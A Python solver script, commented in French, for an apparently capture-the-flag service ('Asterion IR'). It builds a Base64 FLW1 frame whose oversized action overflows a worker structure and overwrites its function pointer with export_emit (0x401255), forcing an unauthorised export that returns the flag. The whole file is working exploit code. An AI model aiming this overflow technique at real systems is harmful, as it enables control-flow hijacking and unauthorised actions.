#!/usr/bin/env python3
"""Asterion IR : rejouer le workflow d'incident et produire l'export accepté.

Le service expose trois routes : GET /api/incident, POST /api/plan et
POST /api/run. La console impose une limite sur les trames en clair, mais
accepte aussi une trame encodée en Base64 (champ "encoding": "base64").

Le worker runnerd (binaire fourni) lit une trame FLW1 :
    "FLW1" | longueur (2 o, gros-boutiste) | contenu
Le premier octet du contenu donne la longueur de l'action. Le worker copie
ensuite l'action dans une structure de 0x30 octets dont le pointeur de
fonction est à l'offset 0x20. Au-delà de 0x28 octets, la copie écrase ce
pointeur : en l'envoyant vers export_emit (0x401255), l'action "export"
aboutit alors que l'état du worker ne l'autorise pas normalement.

Déroulé du solveur :
  1. GET /api/incident  -> identifiant d'incident et actions attendues.
  2. POST /api/plan     -> plan approuvé (collect, freeze, export).
  3. POST /api/run      -> trame collect encodée en Base64 (ACK|collect).
  4. POST /api/run      -> trame d'export qui déborde le pointeur de fonction.
  5. La réponse JSON contient "response" (accusé Base64) et "flag".

Usage :
    python3 solve.py          # exécute tout le parcours et affiche le flag
    python3 solve.py --dry-run  # affiche les trames sans contacter le service
"""

import argparse
import base64
import json
import struct
import urllib.request

BASE_URL = "https://asterion.christmasctf.133713371.xyz"
EXPORT_EMIT = 0x401255
ACTION_COLLECT = b"collect"
ACTION_EXPORT = b"export"


def frame(payload: bytes) -> bytes:
    """Assemble une trame FLW1 : magie, longueur gros-boutiste, contenu."""
    return b"FLW1" + struct.pack(">H", len(payload)) + payload


def encoded_frame(action: bytes) -> str:
    """Trame FLW1 avec l'action, encodée en Base64 pour le champ "frame"."""
    payload = bytes([len(action)]) + action
    return base64.b64encode(frame(payload)).decode("ascii")


def exploit_frame() -> str:
    """Trame d'export : action puis débordement du pointeur vers export_emit.

    Le contenu fait 41 octets : [6] "export" + 25 octets "P" + adresse
    0x401255 en petit-boutiste + un octet de garde. Les 25 octets "P"
    comblent la structure jusqu'à l'offset 0x20, l'adresse écrase ensuite
    le pointeur de fonction du worker.
    """
    payload = bytes([len(ACTION_EXPORT)]) + ACTION_EXPORT
    payload += b"P" * 25
    payload += struct.pack("<Q", EXPORT_EMIT)
    payload += b"X"
    return base64.b64encode(frame(payload)).decode("ascii")


def post_json(path: str, body: dict) -> dict:
    request = urllib.request.Request(
        BASE_URL + path,
        data=json.dumps(body).encode("utf-8"),
        headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        method="POST",
    )
    with urllib.request.urlopen(request, timeout=20) as response:
        return json.loads(response.read().decode("utf-8"))


def get_json(path: str) -> dict:
    request = urllib.request.Request(BASE_URL + path, headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(request, timeout=20) as response:
        return json.loads(response.read().decode("utf-8"))


def run_frame(frame_b64: str) -> dict:
    return post_json("/api/run", {"frame": frame_b64, "encoding": "base64"})


def decode_response(answer: dict) -> str:
    text = answer.get("response", "")
    if not text:
        return ""
    return base64.b64decode(text).decode("utf-8", "replace").strip()


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--dry-run", action="store_true")
    args = parser.parse_args()

    collect = encoded_frame(ACTION_COLLECT)
    exploit = exploit_frame()
    if args.dry_run:
        print("Trame collect (Base64) :", collect)
        print("Trame export (Base64)  :", exploit)
        return

    incident = get_json("/api/incident")
    print(f"Incident : {incident.get('incident_id')} ({incident.get('title')})")
    plan = post_json("/api/plan", {"incident_id": incident.get("incident_id")})
    print(f"Plan     : {plan.get('playbook_id')} -> {', '.join(plan.get('actions', []))}")

    answer_collect = run_frame(collect)
    print(f"Collect  : {decode_response(answer_collect)}")

    answer_export = run_frame(exploit)
    print(f"Export   : {decode_response(answer_export)}")
    flag = answer_export.get("flag", "")
    if flag:
        print(f"Flag     : {flag}")
    else:
        raise SystemExit("Le service n'a pas renvoyé de flag.")


if __name__ == "__main__":
    main()
